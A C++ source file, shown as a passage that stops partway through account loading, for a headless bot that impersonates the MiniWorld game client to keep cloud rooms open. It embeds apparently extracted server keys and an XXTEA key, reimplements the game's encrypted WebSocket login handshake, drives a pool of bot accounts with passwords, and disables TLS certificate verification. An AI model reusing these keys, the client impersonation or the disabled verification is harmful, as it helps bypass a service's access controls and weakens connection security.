// Standalone cross-platform MiniWorld Cloud Room Keeper (Linux / Docker / GitHub Actions / Termux / Windows).
// Runs 100% headlessly pinned strictly to Account #1 in MW_BOT_POOL_JSON / mw_bot_pool.json with zero game client.

#ifdef _WIN32
#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN
#endif
#ifndef NOMINMAX
#define NOMINMAX
#endif
#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <winhttp.h>
using SockType = SOCKET;
constexpr SockType BAD_SOCK = INVALID_SOCKET;
inline void closeSock(SockType s) { if (s != BAD_SOCK) closesocket(s); }
#else
#include <arpa/inet.h>
#include <curl/curl.h>
#include <netdb.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <openssl/err.h>
#include <openssl/ssl.h>
#include <sys/select.h>
#include <sys/socket.h>
#include <sys/time.h>
#include <unistd.h>
using SockType = int;
constexpr SockType BAD_SOCK = -1;
inline void closeSock(SockType s) { if (s >= 0) close(s); }
#endif

#if __has_include(<nlohmann/json.hpp>)
#include <nlohmann/json.hpp>
#else
#include "json.hpp"
#endif

#include <algorithm>
#include <atomic>
#include <chrono>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <ctime>
#include <fstream>
#include <future>
#include <map>
#include <mutex>
#include <random>
#include <set>
#include <sstream>
#include <string>
#include <thread>
#include <unordered_map>
#include <unordered_set>
#include <utility>
#include <vector>

namespace keeper_cloud {

using json = nlohmann::json;

// Centralize protocol endpoints, keys, and runtime tunables so re-targeting edits one block.
namespace CONFIG {
    constexpr const char* ACC_AUTH_URL = "https://acchm.miniworldgame.com:14100/";
    constexpr const char* ACCHM_WS_CONN_URL = "http://acchm-vnz.miniworldgame.com:4000/conn";
    constexpr const char* ACCHM_HTTP_KEY = "#PbW9ssN6H^MxE*vGe9B5r#jX4$sJrdK";
    constexpr const char* CLOUD_BASE_URL = "http://cs-gsmgr-hk.miniworldgame.com";
    constexpr const char* CLOUD_API_URL = "http://cs-apiserver-hk.miniworldgame.com";
    constexpr const char* CHATPUSH_LB_HOST = "http://chatpush.miniworldgame.com:19601";
    constexpr const char* CHATPUSH_KEY = "#Chat@Push.99#";
    constexpr uint8_t CP_ENC_KEY[4] = {18, 35, 52, 69};
    constexpr uint8_t XXTEA_KEY[16] = {
        0xb4, 0x8e, 0x6e, 0xf4, 0x4e, 0xd1, 0x3e, 0xee,
        0x60, 0x61, 0x41, 0x75, 0x0e, 0x72, 0x9c, 0xf4
    };
    constexpr int ENV = 10;
    constexpr const char* CHANNEL = "999";
    constexpr int APP_VER = 67343;
    constexpr const char* APP_VER_STR = "1.7.15";
    constexpr const char* LANG = "vie";
    constexpr const char* COUNTRY = "VN";
    constexpr const char* ZONE = "VNZ";
    constexpr const char* CLIENT_TYPE = "pc";
    constexpr int64_t DEFAULT_MAIN_UIN = 1320892358LL;
    constexpr double AUTH_TTL_SEC = 600.0;
    constexpr double AUTH_FORCE_MIN_AGE_SEC = 15.0;
    constexpr double SYNC_INTERVAL_SEC = 3.0;
    constexpr int TARGET_BUFFER = 4;
    constexpr int MAX_ENSURE_PER_MAP = 6;
    constexpr int MAX_CREATES_PER_TICK = 20;
    constexpr double PENDING_COUNT_TTL_SEC = 10.0;
    constexpr double PENDING_MAX_TTL_SEC = 20.0;
}

namespace {

double nowSec() {
    using namespace std::chrono;
    return duration<double>(system_clock::now().time_since_epoch()).count();
}

int64_t nowMs() {
    using namespace std::chrono;
    return duration_cast<milliseconds>(system_clock::now().time_since_epoch()).count();
}

void sleepMs(int ms) {
    if (ms > 0) std::this_thread::sleep_for(std::chrono::milliseconds(ms));
}

std::string envStr(const char* name, const std::string& def = "") {
    const char* v = std::getenv(name);
    return (v && *v) ? std::string(v) : def;
}

int envInt(const char* name, int def) {
    std::string s = envStr(name);
    if (s.empty()) return def;
    try { return std::stoi(s); } catch (...) { return def; }
}

std::string trim(const std::string& s) {
    size_t a = 0, b = s.size();
    while (a < b && (uint8_t)s[a] <= 0x20) ++a;
    while (b > a && (uint8_t)s[b - 1] <= 0x20) --b;
    return s.substr(a, b - a);
}

std::string toLowerAscii(std::string s) {
    for (char& c : s) if (c >= 'A' && c <= 'Z') c = (char)(c - 'A' + 'a');
    return s;
}

bool isAllDigits(const std::string& s) {
    if (s.empty()) return false;
    for (char c : s) if (c < '0' || c > '9') return false;
    return true;
}

std::vector<std::string> splitWords(const std::string& s) {
    std::vector<std::string> out;
    size_t i = 0;
    while (i < s.size()) {
        while (i < s.size() && (uint8_t)s[i] <= 0x20) ++i;
        size_t j = i;
        while (j < s.size() && (uint8_t)s[j] > 0x20) ++j;
        if (j > i) out.push_back(s.substr(i, j - i));
        i = j;
    }
    return out;
}

std::string timeStr() {
    std::time_t t = std::time(nullptr);
    std::tm tmv{};
#ifdef _WIN32
    localtime_s(&tmv, &t);
#else
    localtime_r(&t, &tmv);
#endif
    char buf[32]{};
    std::strftime(buf, sizeof(buf), "%Y-%m-%d %H:%M:%S", &tmv);
    return buf;
}

std::string jstr(const json& obj, const char* key, const std::string& def = "") {
    if (!obj.is_object() || !obj.contains(key)) return def;
    const auto& v = obj[key];
    if (v.is_string()) return v.get<std::string>();
    if (v.is_number_integer()) return std::to_string(v.get<int64_t>());
    if (v.is_number_unsigned()) return std::to_string(v.get<uint64_t>());
    return def;
}

int64_t jint(const json& obj, const char* key, int64_t def = 0) {
    if (!obj.is_object() || !obj.contains(key)) return def;
    const auto& v = obj[key];
    if (v.is_number_integer()) return v.get<int64_t>();
    if (v.is_number_unsigned()) return (int64_t)v.get<uint64_t>();
    if (v.is_string()) {
        try { return std::stoll(trim(v.get<std::string>())); } catch (...) {}
    }
    return def;
}

// Pure RFC 1321 MD5 implementation to avoid OpenSSL 3 deprecation warnings across Linux distros.
std::string md5Hex(const std::string& input) {
    static const uint32_t K[64] = {
        0xd76aa478,0xe8c7b756,0x242070db,0xc1bdceee,0xf57c0faf,0x4787c62a,0xa8304613,0xfd469501,
        0x698098d8,0x8b44f7af,0xffff5bb1,0x895cd7be,0x6b901122,0xfd987193,0xa679438e,0x49b40821,
        0xf61e2562,0xc040b340,0x265e5a51,0xe9b6c7aa,0xd62f105d,0x02441453,0xd8a1e681,0xe7d3fbc8,
        0x21e1cde6,0xc33707d6,0xf4d50d87,0x455a14ed,0xa9e3e905,0xfcefa3f8,0x676f02d9,0x8d2a4c8a,
        0xfffa3942,0x8771f681,0x6d9d6122,0xfde5380c,0xa4beea44,0x4bdecfa9,0xf6bb4b60,0xbebfbc70,
        0x289b7ec6,0xeaa127fa,0xd4ef3085,0x04881d05,0xd9d4d039,0xe6db99e5,0x1fa27cf8,0xc4ac5665,
        0xf4292244,0x432aff97,0xab9423a7,0xfc93a039,0x655b59c3,0x8f0ccc92,0xffeff47d,0x85845dd1,
        0x6fa87e4f,0xfe2ce6e0,0xa3014314,0x4e0811a1,0xf7537e82,0xbd3af235,0x2ad7d2bb,0xeb86d391
    };
    static const uint32_t S[64] = {
        7,12,17,22, 7,12,17,22, 7,12,17,22, 7,12,17,22,
        5, 9,14,20, 5, 9,14,20, 5, 9,14,20, 5, 9,14,20,
        4,11,16,23, 4,11,16,23, 4,11,16,23, 4,11,16,23,
        6,10,15,21, 6,10,15,21, 6,10,15,21, 6,10,15,21
    };
    std::vector<uint8_t> msg(input.begin(), input.end());
    uint64_t bitLen = (uint64_t)msg.size() * 8ULL;
    msg.push_back(0x80);
    while ((msg.size() % 64) != 56) msg.push_back(0);
    for (int i = 0; i < 8; ++i) msg.push_back((uint8_t)((bitLen >> (i * 8)) & 0xFF));

    uint32_t a0 = 0x67452301, b0 = 0xefcdab89, c0 = 0x98badcfe, d0 = 0x10325476;
    for (size_t off = 0; off < msg.size(); off += 64) {
        uint32_t M[16];
        for (int i = 0; i < 16; ++i) {
            size_t j = off + i * 4;
            M[i] = (uint32_t)msg[j] | ((uint32_t)msg[j + 1] << 8)
                 | ((uint32_t)msg[j + 2] << 16) | ((uint32_t)msg[j + 3] << 24);
        }
        uint32_t A = a0, B = b0, C = c0, D = d0;
        for (uint32_t i = 0; i < 64; ++i) {
            uint32_t F = 0, g = 0;
            if (i < 16) { F = (B & C) | ((~B) & D); g = i; }
            else if (i < 32) { F = (D & B) | ((~D) & C); g = (5 * i + 1) % 16; }
            else if (i < 48) { F = B ^ C ^ D; g = (3 * i + 5) % 16; }
            else { F = C ^ (B | (~D)); g = (7 * i) % 16; }
            F = F + A + K[i] + M[g];
            A = D;
            D = C;
            C = B;
            B = B + ((F << S[i]) | (F >> (32 - S[i])));
        }
        a0 += A; b0 += B; c0 += C; d0 += D;
    }
    uint32_t digest[4] = {a0, b0, c0, d0};
    static const char HEX[] = "0123456789abcdef";
    std::string out;
    out.reserve(32);
    for (int i = 0; i < 4; ++i) {
        for (int b = 0; b < 4; ++b) {
            uint8_t byte = (uint8_t)((digest[i] >> (b * 8)) & 0xFF);
            out.push_back(HEX[(byte >> 4) & 0xF]);
            out.push_back(HEX[byte & 0xF]);
        }
    }
    return out;
}

std::string urlEncode(const std::string& s) {
    static const char HEX[] = "0123456789ABCDEF";
    std::string out;
    for (uint8_t c : s) {
        if ((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9')
            || c == '-' || c == '_' || c == '.' || c == '~') {
            out.push_back((char)c);
        } else {
            out.push_back('%');
            out.push_back(HEX[(c >> 4) & 0xF]);
            out.push_back(HEX[c & 0xF]);
        }
    }
    return out;
}

std::string base64Encode(const uint8_t* data, size_t len) {
    static const char TBL[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    std::string out;
    out.reserve(((len + 2) / 3) * 4);
    for (size_t i = 0; i < len; i += 3) {
        uint32_t v = (uint32_t)data[i] << 16;
        if (i + 1 < len) v |= (uint32_t)data[i + 1] << 8;
        if (i + 2 < len) v |= (uint32_t)data[i + 2];
        out.push_back(TBL[(v >> 18) & 0x3F]);
        out.push_back(TBL[(v >> 12) & 0x3F]);
        out.push_back((i + 1 < len) ? TBL[(v >> 6) & 0x3F] : '=');
        out.push_back((i + 2 < len) ? TBL[v & 0x3F] : '=');
    }
    return out;
}

void randomBytes(uint8_t* out, size_t len) {
    static thread_local std::mt19937_64 rng((uint64_t)nowMs() ^ (uint64_t)std::random_device{}());
    for (size_t i = 0; i < len; ++i) out[i] = (uint8_t)(rng() & 0xFF);
}

std::string randomHex(size_t numBytes) {
    static const char HEX[] = "0123456789abcdef";
    std::vector<uint8_t> buf(numBytes);
    randomBytes(buf.data(), numBytes);
    std::string s;
    s.reserve(numBytes * 2);
    for (uint8_t b : buf) {
        s.push_back(HEX[(b >> 4) & 0xF]);
        s.push_back(HEX[b & 0xF]);
    }
    return s;
}

// ---------------------------------------------------------------------------
// Cross-platform synchronous HTTP/HTTPS helper
// ---------------------------------------------------------------------------
struct HttpResp {
    int status = 0;
    std::string body;
    std::string error;
    bool ok() const { return status >= 200 && status < 300; }
};

#ifdef _WIN32
std::wstring toWide(const std::string& u8) {
    if (u8.empty()) return L"";
    int n = MultiByteToWideChar(CP_UTF8, 0, u8.data(), (int)u8.size(), nullptr, 0);
    if (n <= 0) return L"";
    std::wstring w(n, L'\0');
    MultiByteToWideChar(CP_UTF8, 0, u8.data(), (int)u8.size(), w.data(), n);
    return w;
}

HttpResp httpReq(const std::string& method, const std::string& url, const std::string& body,
                 const std::vector<std::pair<std::string, std::string>>& headers, int timeoutMs) {
    HttpResp res;
    std::wstring wUrl = toWide(url);
    URL_COMPONENTS uc{};
    uc.dwStructSize = sizeof(uc);
    wchar_t hostBuf[256]{}, pathBuf[4096]{};
    uc.lpszHostName = hostBuf; uc.dwHostNameLength = 256;
    uc.lpszUrlPath = pathBuf; uc.dwUrlPathLength = 4096;
    uc.dwExtraInfoLength = (DWORD)-1;
    if (!WinHttpCrackUrl(wUrl.c_str(), (DWORD)wUrl.size(), 0, &uc)) {
        res.error = "crack_url";
        return res;
    }
    std::wstring host(uc.lpszHostName, uc.dwHostNameLength);
    std::wstring path(uc.lpszUrlPath, uc.dwUrlPathLength);
    if (uc.lpszExtraInfo && uc.dwExtraInfoLength > 0) path.append(uc.lpszExtraInfo, uc.dwExtraInfoLength);
    if (path.empty()) path = L"/";

    static HINTERNET sSession = WinHttpOpen(L"MiniWorld/1.7.15", WINHTTP_ACCESS_TYPE_NO_PROXY,
                                            WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!sSession) { res.error = "session"; return res; }
    HINTERNET hConn = WinHttpConnect(sSession, host.c_str(), uc.nPort, 0);
    if (!hConn) { res.error = "connect"; return res; }
    DWORD flags = (uc.nScheme == INTERNET_SCHEME_HTTPS) ? WINHTTP_FLAG_SECURE : 0;
    std::wstring wMethod = toWide(method);
    HINTERNET hReq = WinHttpOpenRequest(hConn, wMethod.c_str(), path.c_str(), nullptr,
                                        WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, flags);
    if (!hReq) { WinHttpCloseHandle(hConn); res.error = "open_req"; return res; }
    WinHttpSetTimeouts(hReq, timeoutMs, timeoutMs, timeoutMs, timeoutMs);
    for (const auto& kv : headers) {
        std::wstring h = toWide(kv.first + ": " + kv.second + "\r\n");
        WinHttpAddRequestHeaders(hReq, h.c_str(), (DWORD)h.size(), WINHTTP_ADDREQ_FLAG_ADD | WINHTTP_ADDREQ_FLAG_REPLACE);
    }
    LPVOID bPtr = body.empty() ? WINHTTP_NO_REQUEST_DATA : const_cast<char*>(body.data());
    if (WinHttpSendRequest(hReq, WINHTTP_NO_ADDITIONAL_HEADERS, 0, bPtr, (DWORD)body.size(), (DWORD)body.size(), 0)
        && WinHttpReceiveResponse(hReq, nullptr)) {
        DWORD code = 0, sz = sizeof(code);
        WinHttpQueryHeaders(hReq, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                            WINHTTP_HEADER_NAME_BY_INDEX, &code, &sz, WINHTTP_NO_HEADER_INDEX);
        res.status = (int)code;
        while (true) {
            DWORD avail = 0;
            if (!WinHttpQueryDataAvailable(hReq, &avail) || avail == 0) break;
            size_t cur = res.body.size();
            res.body.resize(cur + avail);
            DWORD got = 0;
            if (!WinHttpReadData(hReq, res.body.data() + cur, avail, &got)) { res.body.resize(cur); break; }
            res.body.resize(cur + got);
        }
    } else {
        res.error = "send_recv";
    }
    WinHttpCloseHandle(hReq);
    WinHttpCloseHandle(hConn);
    return res;
}
#else
size_t curlWriteCb(char* ptr, size_t size, size_t nmemb, void* userdata) {
    size_t total = size * nmemb;
    static_cast<std::string*>(userdata)->append(ptr, total);
    return total;
}

HttpResp httpReq(const std::string& method, const std::string& url, const std::string& body,
                 const std::vector<std::pair<std::string, std::string>>& headers, int timeoutMs) {
    HttpResp res;
    CURL* curl = curl_easy_init();
    if (!curl) { res.error = "curl_init"; return res; }
    curl_slist* hdrList = nullptr;
    for (const auto& kv : headers) {
        hdrList = curl_slist_append(hdrList, (kv.first + ": " + kv.second).c_str());
    }
    curl_easy_setopt(curl, CURLOPT_URL, url.c_str());
    curl_easy_setopt(curl, CURLOPT_NOSIGNAL, 1L);
    curl_easy_setopt(curl, CURLOPT_TIMEOUT_MS, (long)timeoutMs);
    curl_easy_setopt(curl, CURLOPT_CONNECTTIMEOUT_MS, (long)std::min(timeoutMs, 6000));
    curl_easy_setopt(curl, CURLOPT_USERAGENT, "MiniWorld/1.7.15");
    curl_easy_setopt(curl, CURLOPT_SSL_VERIFYPEER, 0L);
    curl_easy_setopt(curl, CURLOPT_SSL_VERIFYHOST, 0L);
    curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, curlWriteCb);
    curl_easy_setopt(curl, CURLOPT_WRITEDATA, &res.body);
    if (hdrList) curl_easy_setopt(curl, CURLOPT_HTTPHEADER, hdrList);
    if (method == "POST") {
        curl_easy_setopt(curl, CURLOPT_POST, 1L);
        curl_easy_setopt(curl, CURLOPT_POSTFIELDS, body.data());
        curl_easy_setopt(curl, CURLOPT_POSTFIELDSIZE, (long)body.size());
    } else if (method != "GET") {
        curl_easy_setopt(curl, CURLOPT_CUSTOMREQUEST, method.c_str());
        if (!body.empty()) {
            curl_easy_setopt(curl, CURLOPT_POSTFIELDS, body.data());
            curl_easy_setopt(curl, CURLOPT_POSTFIELDSIZE, (long)body.size());
        }
    }
    CURLcode rc = curl_easy_perform(curl);
    if (rc == CURLE_OK) {
        long code = 0;
        curl_easy_getinfo(curl, CURLINFO_RESPONSE_CODE, &code);
        res.status = (int)code;
    } else {
        res.error = curl_easy_strerror(rc);
    }
    if (hdrList) curl_slist_free_all(hdrList);
    curl_easy_cleanup(curl);
    return res;
}
#endif

// ---------------------------------------------------------------------------
// XXTEA + MsgPack + Raw WebSocket s2/s2t minting
// ---------------------------------------------------------------------------
uint32_t xxteaMx(uint32_t z, uint32_t y, uint32_t s, const uint32_t k[4], uint32_t p, uint32_t e) {
    return (((z >> 5) ^ (y << 2)) + ((y >> 3) ^ (z << 4))) ^ ((s ^ y) + (k[(p & 3) ^ e] ^ z));
}

std::vector<uint8_t> xxteaEncrypt(const std::vector<uint8_t>& data) {
    if (data.empty()) return {};
    uint32_t nBytes = (uint32_t)data.size();
    size_t wordsData = (nBytes + ((4 - (nBytes % 4)) % 4)) / 4;
    std::vector<uint32_t> v(1 + wordsData, 0);
    v[0] = htonl(nBytes);
    std::memcpy(&v[1], data.data(), nBytes);
    uint32_t k[4];
    std::memcpy(k, CONFIG::XXTEA_KEY, 16);
    uint32_t n = (uint32_t)v.size() - 1, z = v[n], q = 6 + 52 / (n + 1), s = 0;
    while (q-- > 0) {
        s += 0x9E3779B9u;
        uint32_t e = (s >> 2) & 3;
        for (uint32_t p = 0; p < n; ++p) { v[p] += xxteaMx(z, v[p + 1], s, k, p, e); z = v[p]; }
        v[n] += xxteaMx(z, v[0], s, k, n, e);
        z = v[n];
    }
    std::vector<uint8_t> out(v.size() * 4);
    std::memcpy(out.data(), v.data(), out.size());
    return out;
}

std::vector<uint8_t> xxteaDecrypt(const std::vector<uint8_t>& data) {
    if (data.empty() || (data.size() % 4) != 0) return {};
    size_t cnt = data.size() / 4;
    std::vector<uint32_t> v(cnt);
    std::memcpy(v.data(), data.data(), data.size());
    uint32_t k[4];
    std::memcpy(k, CONFIG::XXTEA_KEY, 16);
    uint32_t n = (uint32_t)cnt - 1, z = v[n], y = v[0], q = 6 + 52 / (n + 1), s = q * 0x9E3779B9u;
    while (s != 0) {
        uint32_t e = (s >> 2) & 3;
        for (uint32_t p = n; p > 0; --p) { z = v[p - 1]; v[p] -= xxteaMx(z, y, s, k, p, e); y = v[p]; }
        z = v[n]; v[0] -= xxteaMx(z, y, s, k, 0, e); y = v[0];
        s -= 0x9E3779B9u;
    }
    uint32_t origLen = ntohl(v[0]);
    if (origLen > (cnt - 1) * 4) return {};
    std::vector<uint8_t> out(origLen);
    if (origLen > 0) std::memcpy(out.data(), &v[1], origLen);
    return out;
}

void mpInt(std::vector<uint8_t>& b, int64_t v) {
    if (v >= 0 && v <= 0x7F) { b.push_back((uint8_t)v); return; }
    if (v >= 0 && v <= 0xFF) { b.push_back(0xCC); b.push_back((uint8_t)v); return; }
    if (v >= 0 && v <= 0xFFFF) { b.push_back(0xCD); b.push_back((uint8_t)(v >> 8)); b.push_back((uint8_t)v); return; }
    if (v >= 0 && v <= 0xFFFFFFFFLL) {
        b.push_back(0xCE);
        for (int sh = 24; sh >= 0; sh -= 8) b.push_back((uint8_t)((v >> sh) & 0xFF));
        return;
    }
    b.push_back(0xD3);
    for (int sh = 56; sh >= 0; sh -= 8) b.push_back((uint8_t)(((uint64_t)v >> sh) & 0xFF));
}

void mpStr(std::vector<uint8_t>& b, const std::string& s) {
    size_t n = s.size();
    if (n <= 31) b.push_back((uint8_t)(0xA0 | n));
    else if (n <= 0xFF) { b.push_back(0xD9); b.push_back((uint8_t)n); }
    else { b.push_back(0xDA); b.push_back((uint8_t)(n >> 8)); b.push_back((uint8_t)n); }
    b.insert(b.end(), s.begin(), s.end());
}

json mpRead(const uint8_t* buf, size_t len, size_t& off) {
    if (off >= len) return nullptr;
    uint8_t b = buf[off++];
    if (b <= 0x7F) return (int64_t)b;
    if (b >= 0xE0) return (int64_t)(int8_t)b;
    if (b >= 0x80 && b <= 0x8F) {
        json d = json::object();
        for (int i = 0; i < (b & 0x0F); ++i) {
            json k = mpRead(buf, len, off);
            json v = mpRead(buf, len, off);
            d[k.is_string() ? k.get<std::string>() : k.dump()] = v;
        }
        return d;
    }
    if (b >= 0x90 && b <= 0x9F) {
        json a = json::array();
        for (int i = 0; i < (b & 0x0F); ++i) a.push_back(mpRead(buf, len, off));
        return a;
    }
    if (b >= 0xA0 && b <= 0xBF) {
        size_t n = b & 0x1F;
        if (off + n > len) { off = len; return ""; }
        std::string s((const char*)buf + off, n);
        off += n;
        return s;
    }
    if (b == 0xC0) return nullptr;
    if (b == 0xC2) return false;
    if (b == 0xC3) return true;
    auto rBE = [&](size_t nb) -> uint64_t {
        uint64_t v = 0;
        for (size_t i = 0; i < nb && off < len; ++i) v = (v << 8) | buf[off++];
        return v;
    };
    if (b == 0xC4 || b == 0xD9) { size_t n = (size_t)rBE(1); n = std::min(n, len - off); std::string s((const char*)buf + off, n); off += n; return s; }
    if (b == 0xC5 || b == 0xDA) { size_t n = (size_t)rBE(2); n = std::min(n, len - off); std::string s((const char*)buf + off, n); off += n; return s; }
    if (b == 0xCC) return (int64_t)rBE(1);
    if (b == 0xCD) return (int64_t)rBE(2);
    if (b == 0xCE) return (int64_t)rBE(4);
    if (b == 0xCF) return (uint64_t)rBE(8);
    if (b == 0xD0) return (int64_t)(int8_t)rBE(1);
    if (b == 0xD1) return (int64_t)(int16_t)rBE(2);
    if (b == 0xD2) return (int64_t)(int32_t)rBE(4);
    if (b == 0xD3) return (int64_t)rBE(8);
    return nullptr;
}

bool setSockTimeout(SockType s, int ms) {
#ifdef _WIN32
    DWORD tv = (DWORD)ms;
    setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, reinterpret_cast<const char*>(&tv), sizeof(tv));
    setsockopt(s, SOL_SOCKET, SO_SNDTIMEO, reinterpret_cast<const char*>(&tv), sizeof(tv));
#else
    timeval tv{};
    tv.tv_sec = ms / 1000;
    tv.tv_usec = (ms % 1000) * 1000;
    setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
    setsockopt(s, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));
#endif
    return true;
}

bool sendAllBytes(SockType s, const void* data, size_t len) {
    const char* p = static_cast<const char*>(data);
    size_t sent = 0;
    while (sent < len) {
        int n = (int)send(s, p + sent, (int)(len - sent), 0);
        if (n <= 0) return false;
        sent += (size_t)n;
    }
    return true;
}

bool fetchWsS2(int64_t uin, const std::string& token, const std::string& devId, std::string& outS2, std::string& outS2t) {
    HttpResp cResp = httpReq("GET", CONFIG::ACCHM_WS_CONN_URL, "", {{"User-Agent", "MiniWorld/1.7.15"}}, 5000);
    std::string rest = cResp.ok() ? trim(cResp.body) : "";
    if (rest.empty()) rest = "ws://acchm-vnz.miniworldgame.com:4011/";
    if (rest.rfind("ws://", 0) == 0) rest = rest.substr(5);
    else if (rest.rfind("http://", 0) == 0) rest = rest.substr(7);
    if (rest.empty()) return false;

    size_t slash = rest.find('/');
    std::string hostPort = (slash == std::string::npos) ? rest : rest.substr(0, slash);
    std::string path = (slash == std::string::npos) ? "/" : rest.substr(slash);
    size_t colon = hostPort.find(':');
    std::string host = (colon == std::string::npos) ? hostPort : hostPort.substr(0, colon);
    std::string portStr = (colon == std::string::npos) ? "80" : hostPort.substr(colon + 1);

    addrinfo hints{};
    hints.ai_family = AF_INET;
    hints.ai_socktype = SOCK_STREAM;
    addrinfo* res = nullptr;
    if (getaddrinfo(host.c_str(), portStr.c_str(), &hints, &res) != 0 || !res) return false;
    SockType sock = socket(res->ai_family, res->ai_socktype, res->ai_protocol);
    if (sock == BAD_SOCK) { freeaddrinfo(res); return false; }
    setSockTimeout(sock, 6000);
    if (connect(sock, res->ai_addr, (int)res->ai_addrlen) != 0) {
        freeaddrinfo(res);
        closeSock(sock);
        return false;
    }
    freeaddrinfo(res);

    uint8_t keyRaw[16];
    randomBytes(keyRaw, 16);
    std::string req =
        "GET " + path + " HTTP/1.1\r\n"
        "Host: " + hostPort + "\r\n"
        "Upgrade: websocket\r\n"
        "Connection: Upgrade\r\n"
        "Sec-WebSocket-Key: " + base64Encode(keyRaw, 16) + "\r\n"
        "Sec-WebSocket-Version: 13\r\n\r\n";
    if (!sendAllBytes(sock, req.data(), req.size())) { closeSock(sock); return false; }

    std::string hdr;
    char buf[2048];
    while (hdr.find("\r\n\r\n") == std::string::npos) {
        int r = (int)recv(sock, buf, sizeof(buf), 0);
        if (r <= 0) { closeSock(sock); return false; }
        hdr.append(buf, (size_t)r);
        if (hdr.size() > 16384) { closeSock(sock); return false; }
    }
    size_t endHdr = hdr.find("\r\n\r\n");
    if (hdr.substr(0, hdr.find("\r\n")).find("101") == std::string::npos) { closeSock(sock); return false; }
    std::vector<uint8_t> extra;
    if (endHdr + 4 < hdr.size()) extra.assign(hdr.begin() + (ptrdiff_t)(endHdr + 4), hdr.end());

    auto recvBuf = [&](uint8_t* dst, size_t n) -> bool {
        size_t got = 0;
        if (!extra.empty()) {
            size_t take = std::min(n, extra.size());
            std::memcpy(dst, extra.data(), take);
            extra.erase(extra.begin(), extra.begin() + (ptrdiff_t)take);
            got += take;
        }
        while (got < n) {
            int r = (int)recv(sock, reinterpret_cast<char*>(dst + got), (int)(n - got), 0);
            if (r <= 0) return false;
            got += (size_t)r;
        }
        return true;
    };

    std::vector<uint8_t> authMp;
    authMp.push_back(0x94);
    mpInt(authMp, 0);
    mpInt(authMp, 1);
    mpStr(authMp, token);
    authMp.push_back(0x89);
    mpStr(authMp, "appid"); mpInt(authMp, std::stoi(CONFIG::CHANNEL));
    mpStr(authMp, "uin"); mpInt(authMp, uin);
    mpStr(authMp, "lang"); mpStr(authMp, CONFIG::LANG);
    mpStr(authMp, "country"); mpStr(authMp, CONFIG::COUNTRY);
    mpStr(authMp, "zone"); mpStr(authMp, CONFIG::ZONE);
    mpStr(authMp, "device_id"); mpStr(authMp, devId);
    mpStr(authMp, "app_version"); mpStr(authMp, CONFIG::APP_VER_STR);
    mpStr(authMp, "channel"); mpInt(authMp, std::stoi(CONFIG::CHANNEL));
    mpStr(authMp, "client_type"); mpStr(authMp, CONFIG::CLIENT_TYPE);

    auto enc = xxteaEncrypt(authMp);
    uint8_t mask[4];
    randomBytes(mask, 4);
    std::vector<uint8_t> frame;
    frame.push_back(0x82);
    if (enc.size() < 126) frame.push_back((uint8_t)(0x80 | enc.size()));
    else { frame.push_back(0x80 | 126); frame.push_back((uint8_t)(enc.size() >> 8)); frame.push_back((uint8_t)enc.size()); }
    frame.insert(frame.end(), mask, mask + 4);
    for (size_t i = 0; i < enc.size(); ++i) frame.push_back(enc[i] ^ mask[i & 3]);
    if (!sendAllBytes(sock, frame.data(), frame.size())) { closeSock(sock); return false; }

    uint8_t fhdr[2]{};
    if (!recvBuf(fhdr, 2)) { closeSock(sock); return false; }
    uint64_t flen = fhdr[1] & 0x7F;
    if (flen == 126) {
        uint8_t ext[2]{};
        if (!recvBuf(ext, 2)) { closeSock(sock); return false; }
        flen = ((uint64_t)ext[0] << 8) | ext[1];
    } else if (flen == 127) {
        uint8_t ext[8]{};
        if (!recvBuf(ext, 8)) { closeSock(sock); return false; }
        flen = 0;
        for (int i = 0; i < 8; ++i) flen = (flen << 8) | ext[i];
    }
    uint8_t fmask[4]{};
    bool masked = (fhdr[1] & 0x80) != 0;
    if (masked && !recvBuf(fmask, 4)) { closeSock(sock); return false; }
    if (flen == 0 || flen > 1048576) { closeSock(sock); return false; }
    std::vector<uint8_t> raw((size_t)flen);
    if (!recvBuf(raw.data(), (size_t)flen)) { closeSock(sock); return false; }
    closeSock(sock);
    if (masked) for (size_t i = 0; i < raw.size(); ++i) raw[i] ^= fmask[i & 3];

    auto dec = xxteaDecrypt(raw);
    size_t off = 0;
    json hbResp = mpRead(dec.data(), dec.size(), off);
    if (!hbResp.is_array() || hbResp.size() < 4 || !hbResp[3].is_string()) return false;
    std::string s2All = hbResp[3].get<std::string>();
    size_t pos = s2All.find('_');
    outS2 = (pos == std::string::npos) ? s2All : s2All.substr(0, pos);
    outS2t = (pos == std::string::npos) ? "" : s2All.substr(pos + 1);
    return outS2.size() == 32 && !outS2t.empty();
}

// ---------------------------------------------------------------------------
// Pool Account & Auth Manager
// ---------------------------------------------------------------------------
struct PoolAccount {
    int64_t uin = 0;
    std::string passwd;
    std::string devId;
};

struct AuthToken {
    int64_t uin = 0;
    std::string s2;
    std::string s2t;
    double ts = 0.0;
};

std::mutex gAuthMtx;
std::vector<PoolAccount> gPool;
std::vector<PoolAccount> gAllPool;
std::unordered_set<std::string> gOwnedUins;
std::string gMainUinStr = "1320892358";
AuthToken gActiveAuth;
std::unordered_map<int64_t, AuthToken> gAuthByUin;
double gLastMissingLogTs = 0.0;

void loadPoolAccounts() {
    std::lock_guard<std::mutex> lk(gAuthMtx);
    gPool.clear();
    gAllPool.clear();
    gOwnedUins.clear();
    int64_t mainUin = CONFIG::DEFAULT_MAIN_UIN;
    std::string envMain = trim(envStr("MW_SELF_UIN"));
    if (isAllDigits(envMain)) mainUin = std::stoll(envMain);
    gMainUinStr = std::to_string(mainUin);
    gOwnedUins.insert(gMainUinStr);

    json raw = json::array();
    std::string envJson = trim(envStr("MW_BOT_POOL_JSON"));
    if (!envJson.empty()) {
        try { raw = json::parse(envJson); } catch (...) {}
